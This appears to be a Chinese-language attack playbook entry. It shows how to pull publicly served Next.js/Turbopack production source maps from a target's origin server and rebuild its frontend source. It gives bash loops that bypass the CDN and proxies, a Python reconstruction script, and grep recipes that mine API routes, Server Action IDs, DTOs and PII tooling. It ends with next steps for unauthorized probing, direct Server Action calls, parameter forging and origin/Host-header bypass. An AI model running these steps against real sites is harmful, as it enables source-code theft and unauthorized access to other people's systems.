# Next.js + Turbopack 生产 source map 匿名下发 → 全量前端源码与后端契约泄露

## 结论
生产环境把全部 Next.js 客户端构建 chunk 的 source map 以 `application/json` 匿名公开在
`/_next/static/chunks/<hash>.js.map`，`sourcesContent` 直接给出业务源文件原文。本次还原 273 个源文件、27 份 map 全 200（约 7.8MB）。

## 前置
- 目标为 Next.js App Router，构建产物经 CDN 分发但**站点自身源站也直出** `/_next/static/`
- 构建未关闭 source map
- 无需认证 / Cookie / Token
- 客户端必须 `curl --noproxy '*'`（本机 fake-ip/企业代理会造出假 403 或假 200）
- 请求间隔 ≥1s，单线程

## 关键认知（最容易踩的两点）
1. **turbopack 下 js 名与 map 名是两套独立哈希**。chunk `3eiwxr3hq5gn1.js` 的 map 叫 `0l1gn9_hcw66q.js.map`，
   必须从 chunk 尾部 `//# sourceMappingURL=...` 读，不能用 js 名 + `.js.map` 猜。
2. **CDN 侧对 .map 常回 403**（CloudFront `ERROR: The request could not be satisfied` / `AccessDenied` 919B），
   而同一路径打**站点自身源站**返回 200。判定必须以源站结果为准。

## 复现步骤

### 1) 取 chunk 清单
```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -H "User-Agent: $UA" "$T/" -o index.html
grep -oE '_next/static/chunks/[A-Za-z0-9_.-]+\.js' index.html | sort -u > chunks.txt
```
首页 HTML 里通常还带部署 id：`...chunks/<name>.js?dpl=dev-<sha>`，请求 map 时可不带。

### 2) 逐 chunk 解出 map 名并打源站
```bash
mkdir -p maps
while read -r c; do
  n=$(basename "$c" .js)
  smu=$(curl -sS --noproxy '*' -H "User-Agent: $UA" "$T/_next/static/chunks/$n.js" \
        | grep -oE 'sourceMappingURL=[^[:space:]]+' | tail -1 | cut -d= -f2)
  [ -z "$smu" ] && { echo "NO_MAP $n"; continue; }
  code=$(curl -sS --noproxy '*' -H "User-Agent: $UA" \
         -w '%{http_code} %{content_type} %{size_download}' \
         -o "maps/$smu" "$T/_next/static/chunks/$smu")
  echo "$smu -> $code"
  sleep 1
done < chunks.txt
```

### 3) 判据（缺一不可）
- HTTP 200
- `Content-Type: application/json`（不是 text/html）
- body 可 JSON 解析且同时含 `sources` 与 `sourcesContent`
- 单份大小常见 100KB ~ 2MB+

> 注意：SPA fallback 对任意不存在路径也回 200 HTML，只看状态码会误判。必须看 content-type + JSON 解析。

### 4) 还原源码树（离线）
```python
import json, os, re
os.makedirs("src", exist_ok=True)
for fn in os.listdir("maps"):
    if not fn.endswith(".map"):
        continue
    d = json.load(open("maps/" + fn))
    for s, c in zip(d.get("sources", []), d.get("sourcesContent") or []):
        if not c:
            continue
        p = re.sub(r'^(turbopack|webpack):///+(\[project\]/)?', '', s).replace("..", "_")
        p = os.path.normpath(os.path.join("src", p))
        os.makedirs(os.path.dirname(p), exist_ok=True)
        open(p, "w").write(c)
```

### 5) 从源码提取后端攻击面
```bash
# 后端 API 路由（常以注释形式的契约存在）
grep -rnE 'Base:|GET |POST |PUT |DELETE |PATCH |/api/' src | head -300
# 前端调用点
grep -rnE 'fetch\(|axios|\$fetch' src | grep -oE '"/api/[^"]+' | sort -u
# Server Action id（40 位十六进制）与名称
grep -rnE '[0-9a-f]{40}' src | head -200
# DTO / 权限 / PII 工具
grep -rnE 'interface |type |helper|use-' src | head -300
```
本次典型产出：
- 后端基址与路由模板：`/api/v1/<svc>/:tenant/<resource>`；`GET /live?<id_param>=`；`PUT /association`
- 字段级 DTO：如 `DealerScope{id,name,entities,branches,configs}` 等
- 12 个 Server Action 的 id + 名称（getDealerScope / getHistory / getDownloadUrl / uploadS3 / sendToReview / upsertEntity / deleteEntity ...）
- 权限组件与 PII 校验工具（cuil/rut/use-person-id）

### 6) 后续利用方向
- 按契约逐条做未授权探测（记 200/401/403/404 四态，200 才算漏洞）
- Server Action id 可作为直接调用候选，但**鉴权是否缺失必须实测**，不要凭源码推断
- DTO 字段用于越权/参数伪造时的精确取值

## 失败原因清单
- 猜 `<js名>.js.map` → 404/HTML：map 名是独立哈希，改读 `sourceMappingURL`
- 打 CDN 域名 → 403 AccessDenied：改打站点自身源站路径
- 未加 `--noproxy '*'` → 代理页假 200/假 403
- 200 但是 HTML → SPA fallback，不是 map
- 生产构建关闭 source map（无 `sourceMappingURL`）→ 此路不通
- 源站不直出 `/_next/static` → 先做源站 IP / Host 头绕过（KB 94），再回来取